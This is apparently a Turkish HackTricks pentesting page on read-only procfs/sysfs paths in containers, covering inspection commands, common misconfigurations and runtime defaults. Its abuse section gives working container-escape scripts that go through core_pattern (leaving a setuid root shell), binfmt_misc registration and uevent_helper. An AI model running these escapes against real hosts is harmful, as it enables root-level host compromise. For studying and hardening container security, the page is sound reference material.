# <span class="translation-source-anchor" id="read-only-system-paths"></span>Salt okunur sistem yolları

{{#include ../../../../banners/hacktricks-training.md}}

Salt okunur sistem yolları, maskelenmiş yollardan ayrı bir koruma katmanıdır. Bir yolu tamamen gizlemek yerine çalışma zamanı yolu görünür kılar, ancak salt okunur olarak bağlar. Bu, okuma erişiminin kabul edilebilir veya operasyonel açıdan gerekli olabileceği, ancak yazmanın çok tehlikeli olacağı seçili procfs ve sysfs konumlarında yaygındır.

Amaç açıktır: birçok çekirdek arayüzü yazılabilir olduğunda çok daha tehlikeli hâle gelir. Salt okunur bağlama, keşif açısından sağladığı tüm değeri ortadan kaldırmaz; ancak ele geçirilmiş bir iş yükünün bu yol üzerinden çekirdekle ilişkili temel dosyaları değiştirmesini önler.

## <span class="translation-source-anchor" id="operation"></span>İşleyiş

Çalışma zamanları proc/sys görünümünün bazı kısımlarını sıklıkla salt okunur olarak işaretler. Çalışma zamanına ve ana makineye bağlı olarak bunlar şu yolları içerebilir:

- `/proc/sys`
- `/proc/sysrq-trigger`
- `/proc/irq`
- `/proc/bus`

Gerçek liste değişiklik gösterir, ancak model aynıdır: gerektiğinde görünürlüğe izin ver, değişiklik yapmayı varsayılan olarak engelle.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>Laboratuvar

Docker tarafından tanımlanan salt okunur yol listesini inceleyin:

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'
```

Bağlanan proc/sys görünümünü kapsayıcının içinden inceleyin:

```bash
mount | grep -E '/proc|/sys'
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head
find /sys -maxdepth 3 -writable 2>/dev/null | head
```

## <span class="translation-source-anchor" id="security-impact"></span>Güvenlik Etkisi

Salt okunur sistem yolları, ana makineyi etkileyen çok sayıda kötüye kullanımın kapsamını daraltır. Bir saldırgan procfs veya sysfs'yi inceleyebilse bile, buralara yazamaması; çekirdek ayarları, çökme işleyicileri, modül yükleme yardımcıları veya diğer denetim arayüzleri üzerinden doğrudan değişiklik yapma yollarının çoğunu ortadan kaldırır. Maruziyet tamamen ortadan kalkmaz, ancak bilgi ifşasından ana makineyi etkilemeye geçiş zorlaşır.

## <span class="translation-source-anchor" id="misconfigurations"></span>Yanlış Yapılandırmalar

Başlıca hatalar; hassas yolların maskesini kaldırmak veya bunları yeniden salt okunurdan salt yazılabilir duruma bağlamak, ana makinenin proc/sys içeriğini yazılabilir bağlama bağlarıyla doğrudan açığa çıkarmak ya da daha güvenli çalışma zamanı varsayılanlarını fiilen devre dışı bırakan ayrıcalıklı kipleri kullanmaktır. Kubernetes'te `procMount: Unmasked` ve ayrıcalıklı iş yükleri, genellikle daha zayıf proc korumasıyla birlikte görülür.<sup>[[2]](#references)</sup> Sık karşılaşılan bir başka operasyonel hata da çalışma zamanının genellikle bu yolları salt okunur olarak bağlaması nedeniyle tüm iş yüklerinin hâlâ bu varsayılanı devraldığını varsaymaktır.

## <span class="translation-source-anchor" id="abuse"></span>Kötüye Kullanım

Koruma zayıfsa, yazılabilir proc/sys girdilerini arayarak başlayın:

```bash
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50   # Find writable kernel tunables reachable from the container
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50        # Find writable sysfs entries that may affect host devices or kernel state
```

Yazılabilir girdiler bulunduğunda, öncelikli olarak incelenmesi gereken yollar şunlardır:

```bash
cat /proc/sys/kernel/core_pattern 2>/dev/null        # Crash handler path; writable access can lead to host code execution after a crash
cat /proc/sys/kernel/modprobe 2>/dev/null            # Kernel module helper path; useful to evaluate helper-path abuse opportunities
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null      # Whether binfmt_misc is active; writable registration may allow interpreter-based code execution
cat /proc/sys/vm/panic_on_oom 2>/dev/null            # Global OOM handling; useful for evaluating host-wide denial-of-service conditions
cat /sys/kernel/uevent_helper 2>/dev/null            # Helper executed for kernel uevents; writable access can become host code execution
```

Bu komutların ortaya çıkarabilecekleri:

- `/proc/sys` altındaki yazılabilir girdiler, kapsayıcının yalnızca inceleme yapmakla kalmayıp ana makinenin çekirdek davranışını da değiştirebildiği anlamına gelir.
- `core_pattern` özellikle önemlidir; çünkü ana makineye yönelik yazılabilir bir değer, bir boru işleyicisi ayarlandıktan sonra bir sürecin çökertilmesiyle ana makinede kod yürütme yoluna dönüştürülebilir.
- `modprobe`, modül yüklemeyle ilgili akışlarda çekirdeğin kullandığı yardımcı programı gösterir; yazılabilir olduğunda klasik bir yüksek değerli hedeftir.
- `binfmt_misc`, özel yorumlayıcı kaydının mümkün olup olmadığını gösterir. Kayıt yazılabilir durumdaysa bu, yalnızca bilgi sızıntısı olmaktan çıkıp bir kod yürütme aracına dönüşebilir.
- `panic_on_oom`, ana makinenin tamamını etkileyen bir çekirdek kararını kontrol eder ve bu nedenle kaynak tükenmesini ana makinede hizmet engellemeye dönüştürebilir.
- `uevent_helper`, yazılabilir bir sysfs yardımcı yolunun ana makine bağlamında kod yürütmeye yol açmasının en açık örneklerinden biridir.

Dikkat çekici bulgular arasında, normalde salt okunur olması gereken ve ana makineye yönelik proc ayarlarının veya sysfs girdilerinin yazılabilir olması yer alır. Bu noktada iş yükü, kısıtlı bir kapsayıcı görünümünden çıkarak çekirdek üzerinde kayda değer bir etki oluşturabilecek duruma gelmiştir.

### <span class="translation-source-anchor" id="full-example-core_pattern-host-escape"></span>Tam Örnek: `core_pattern` ile Ana Makine Kapsayıcısından Kaçış

`/proc/sys/kernel/core_pattern` kapsayıcının içinden yazılabiliyorsa ve ana makinenin çekirdek görünümüne işaret ediyorsa, çökme sonrasında bir yük çalıştırmak için kötüye kullanılabilir:

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

Yol gerçekten ana makinenin çekirdeğine ulaşıyorsa yük ana makinede çalışır ve geride setuid bir kabuk bırakır.

### <span class="translation-source-anchor" id="tam-örnek-binfmt_misc-registration"></span><span class="translation-source-anchor" id="full-example-binfmt_misc-registration"></span>Tam Örnek: `binfmt_misc` Kaydı

`/proc/sys/fs/binfmt_misc/register` yazılabiliyorsa, eşleşen dosya çalıştırıldığında özel bir yorumlayıcı kaydı kod yürütülmesini sağlayabilir:

```bash
mount | grep binfmt_misc || mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
cat <<'EOF' > /tmp/h
#!/bin/sh
id > /tmp/binfmt.out
EOF
chmod +x /tmp/h
printf ':hack:M::HT::/tmp/h:\n' > /proc/sys/fs/binfmt_misc/register
printf 'HT' > /tmp/test.ht
chmod +x /tmp/test.ht
/tmp/test.ht
cat /tmp/binfmt.out
```

Ana makineye yönelik yazılabilir bir `binfmt_misc` üzerinde sonuç, çekirdeğin tetiklediği yorumlayıcı yolunda kod yürütülmesidir.

### <span class="translation-source-anchor" id="full-example-uevent_helper"></span>Tam Örnek: `uevent_helper`

`/sys/kernel/uevent_helper` yazılabiliyorsa, eşleşen bir olay tetiklendiğinde çekirdek ana makinedeki bir yardımcı program yolunu çağırabilir:

```bash
cat <<'EOF' > /tmp/evil-helper
#!/bin/sh
id > /tmp/uevent.out
EOF
chmod +x /tmp/evil-helper
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
echo "$overlay/tmp/evil-helper" > /sys/kernel/uevent_helper
echo change > /sys/class/mem/null/uevent
cat /tmp/uevent.out
```

Bunun bu kadar tehlikeli olmasının nedeni, yardımcı program yolunun güvenli ve yalnızca kapsayıcıya özgü bir bağlamdan değil, ana makinenin dosya sistemi açısından çözümlenmesidir.

## <span class="translation-source-anchor" id="checks"></span>Kontroller

Bu denetimler, procfs/sysfs görünürlüğünün gerektiği yerlerde salt okunur olup olmadığını ve iş yükünün hassas çekirdek arayüzlerini hâlâ değiştirip değiştiremediğini belirler.

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'   # Runtime-declared read-only paths
mount | grep -E '/proc|/sys'                                      # Actual mount options
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head           # Writable procfs tunables
find /sys -maxdepth 3 -writable 2>/dev/null | head                # Writable sysfs paths
```

Burada dikkat edilmesi gerekenler:

- Güvenliği güçlendirilmiş sıradan bir iş yükü, çok az sayıda yazılabilir proc/sys girdisi sunmalıdır.
- Yazılabilir `/proc/sys` yolları çoğu zaman sıradan okuma erişiminden daha önemlidir.
- Çalışma zamanı bir yolun salt okunur olduğunu söylüyor ancak yol uygulamada yazılabiliyorsa bağlama yayılımını, bind mount'ları ve ayrıcalık ayarlarını dikkatle gözden geçirin.

## <span class="translation-source-anchor" id="runtime-varsayılanları"></span><span class="translation-source-anchor" id="runtime-defaults"></span>Çalışma Zamanı Varsayılanları

| Çalışma zamanı / platform | Varsayılan durum | Varsayılan davranış | Yaygın manuel zayıflatma yöntemleri |
| --- | --- | --- | --- |
| Docker Engine | Varsayılan olarak etkin | Docker, hassas proc girdileri için varsayılan salt okunur yolların listesini tanımlar | ana makinenin proc/sys bağlamalarını açığa çıkarma, `--privileged` |
| Podman | Varsayılan olarak etkin | Podman, açıkça gevşetilmediği sürece varsayılan salt okunur yolları uygular | `--security-opt unmask=ALL`, geniş kapsamlı ana makine bağlamaları, `--privileged` |
| Kubernetes | Çalışma zamanı varsayılanlarını devralır | Pod ayarları veya ana makine bağlamalarıyla gevşetilmediği sürece, temel çalışma zamanının salt okunur yol modelini kullanır | `procMount: Unmasked`, ayrıcalıklı iş yükleri, yazılabilir ana makine proc/sys bağlamaları |
| Kubernetes altında containerd / CRI-O | Çalışma zamanı varsayılanı | Genellikle OCI/çalışma zamanı varsayılanlarına dayanır | Kubernetes satırıyla aynıdır; çalışma zamanı yapılandırmasındaki doğrudan değişiklikler davranışı zayıflatabilir |

Önemli nokta şu: salt okunur sistem yolları genellikle çalışma zamanının varsayılanı olarak bulunur, ancak ayrıcalıklı modlar veya ana makine bağlamalarıyla kolayca etkisiz hâle getirilebilir.

## <span class="translation-source-anchor" id="referanslar"></span><span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [OCI Çalışma Zamanı Spesifikasyonu: Linux Kapsayıcı Yapılandırması (maskedPaths / readonlyPaths)](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md)
- [2] [Kubernetes API Referansı: Pod v1 (SecurityContext.procMount)](https://kubernetes.io/docs/reference/kubernetes-api/workload-resources/pod-v1/)

{{#include ../../../../banners/hacktricks-training.md}}
